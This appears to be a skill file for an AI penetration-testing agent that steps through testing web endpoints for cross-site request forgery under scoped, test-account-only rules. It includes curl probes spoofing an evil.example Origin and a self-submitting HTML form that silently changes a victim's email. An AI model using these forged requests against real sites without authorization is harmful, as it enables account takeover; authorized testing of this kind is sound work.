---
name: harness-csrf
description: "Test cross-site request forgery: token presence, token validation, SameSite cookies, Origin/Referer checks, method and content-type bypasses, and login CSRF. Proof is a forged cross-origin state change."
---

# CSRF — cross-site request forgery

Source: `testing-csrf`, `testing-samesite`, `testing-login-csrf` (SameSite=Lax GET state-change, double-submit cookie not bound to session, Origin/Referer absent-allowed, JSON endpoint accepting `text/plain`).

A CSRF finding is never "no token present." It is a **forged request, issued cross-origin, that the server accepted and persisted a state change for** — reproduced with a negative control that proves the protection would otherwise have blocked it.

## Gate

Approved `host` only, test accounts only. Every command via `cyber_process` `argv`, or `burpsuite.repeater_send_request` when a captured session is in Burp. Mutate one request at a time; never replay a forged state change against real user data. → `harness-vuln-triage` before `cyber_finding`.

Identify the state-changing action under test (password change, email change, fund transfer, role grant, setting toggle). A read-only endpoint cannot carry a CSRF finding.

## Steps

### 1. Baseline — capture the legitimate request

Drive the action once as the authenticated test user and record the exact request the browser sends. Keep the full request as the baseline observation.

```
cyber_process argv=["curl","-sS","-D","-","-b","<cookiejar>","-H","Content-Type: application/x-www-form-urlencoded","--data","email=baseline@test.example&csrf_token=<captured>","<url>/account/email"]
```

Note every anti-CSRF signal present: a token field/header, the `Set-Cookie` `SameSite` attribute, and whether the server checks `Origin`/`Referer`.

### 2. Token presence and binding

| Mutation | argv change | Accepted = candidate |
|---|---|---|
| Remove token field entirely | drop `csrf_token` from `--data` | state change still applied |
| Empty token | `csrf_token=` | applied |
| Token from a second test account | swap in account B's token | applied (token not bound to session) |
| Static/predictable token | compare token across 3 fresh logins | token constant or guessable |

```
cyber_process argv=["curl","-sS","-D","-","-b","<cookiejar>","-H","Content-Type: application/x-www-form-urlencoded","--data","email=notoken@test.example","<url>/account/email"]
```

If the server returns the same success classification as the baseline and the change persists on re-read, the token is not enforced for that endpoint.

### 3. Method bypass — GET or override for a state change

```
cyber_process argv=["curl","-sS","-D","-","-b","<cookiejar>","<url>/account/email?email=getcsrf@test.example"]
```

If a `POST`-only action also accepts `GET` (or `X-HTTP-Method-Override: POST`) and applies the change, the action is forgeable with a simple `<img>`/link — record it.

### 4. SameSite cookie analysis

```
cyber_process argv=["curl","-sS","-D","-","-o","/dev/null","<url>/login"]
```

Parse the session `Set-Cookie`:

| SameSite value | Cross-site POST sends cookie | Cross-site top-level GET sends cookie |
|---|---|---|
| absent (browser default Lax) | no | yes — GET state change still forgeable |
| `Lax` | no | yes — same |
| `None` (with `Secure`) | yes — fully forgeable | yes |
| `Strict` | no | no — strong control |

`SameSite=None` or a `Lax`/absent cookie paired with a GET-accepting state change (step 3) is an exploitable chain. `SameSite=Strict` on the session cookie is a negative control for classic cross-site POST.

### 5. Origin / Referer validation

Resend the baseline request with a forged cross-origin context:

```
cyber_process argv=["curl","-sS","-D","-","-b","<cookiejar>","-H","Origin: https://evil.example","-H","Content-Type: application/x-www-form-urlencoded","--data","email=forged@test.example&csrf_token=<captured>","<url>/account/email"]
```

Then with `Referer` removed entirely. If the server accepts a request whose `Origin` is attacker-controlled (or missing), its Origin/Referer check is absent or fail-open.

### 6. Content-Type / JSON CSRF

If the endpoint takes JSON, test whether it also accepts a simple-request content type (form-encoded or `text/plain`), which a cross-origin HTML form can send without a CORS preflight:

```
cyber_process argv=["curl","-sS","-D","-","-b","<cookiejar>","-H","Content-Type: text/plain","--data","{\"email\":\"plaincsrf@test.example\"}","<url>/api/account/email"]
```

Accepted as `text/plain` and no custom-header requirement → forgeable via a cross-origin form POST.

### 7. Login CSRF

Forge a login with attacker-controlled credentials, so the victim is silently signed into the attacker's account:

```
cyber_process argv=["curl","-sS","-D","-","-c","<attacker-jar>","-H","Content-Type: application/x-www-form-urlencoded","--data","username=attacker@test.example&password=<attacker-pw>","<url>/login"]
```

If `/login` has no CSRF token bound to a pre-session, it is login-CSRF forgeable — record the attacker session the server issues.

### 8. Proof-of-concept — the forged page

For a confirmed bypass, the proof is a self-submitting cross-origin form. Host it, load it as the victim test account, and capture the resulting state change:

```html
<form action="https://<target>/account/email" method="POST">
  <input name="email" value="pwned@evil.example">
</form>
<script>document.forms[0].submit()</script>
```

Re-read the account as the victim to show the value changed. That re-read is the finding's core observation.

### 9. Negative controls

| Control | Probe | Expected when protected |
|---|---|---|
| Valid token, same-origin | baseline request unchanged | accepted (shows the action works) |
| Token removed on a **protected** endpoint | drop token | rejected (403 / "invalid token") |
| Cross-origin `Origin: https://evil.example` on protected endpoint | step 5 | rejected |
| `SameSite=Strict` session cookie | cross-site POST | cookie not sent, action fails |
| Second account's token | step 2 swap on protected endpoint | rejected |

A protected endpoint that correctly rejects the forged request is the negative control that makes an exploitable endpoint elsewhere a real finding.

### Stop

Forging state changes against real user accounts, chaining to account takeover on production, replaying a captured victim session beyond the single PoC.

### Evidence ids

Keep the baseline request, each token mutation, the method-bypass probe, the SameSite parse, the Origin/Referer probe, the content-type probe, the login-CSRF attempt, the forged-PoC re-read, and every negative control as separate observations. Record full request and response headers.

## Verification scenarios

| Scenario | Observation | Expected classification |
|---|---|---|
| Token removed + change persists + protected endpoint rejects | token not enforced | CSRF candidate |
| Account B token accepted for account A action | token not session-bound | CSRF candidate |
| GET applies a POST-only state change + Lax/absent cookie | method + cookie chain | GET CSRF candidate |
| `Origin: https://evil.example` accepted | Origin check fail-open | CSRF candidate |
| JSON endpoint accepts `text/plain` form body | no preflight required | JSON CSRF candidate |
| `/login` has no pre-session token | forged login issues attacker session | login-CSRF candidate |
| `SameSite=Strict` + token rejected cross-origin | protection holds | negative control confirmed |
| Token missing but `SameSite=Strict` enforced | no cross-site delivery | informational, not exploitable |

A missing token alone is informational. The finding is the **forged cross-origin request the server accepted plus the persisted state change**, with a control proving a protected path rejects it.

## Done

`cyber_finding` cites the forged request, the persisted state change (re-read observation), the specific protection that failed (token / SameSite / Origin), and the negative control. A missing token on an endpoint that `SameSite=Strict` already shields from cross-site delivery stays informational. Untested state-changing actions stay `not-tested`.
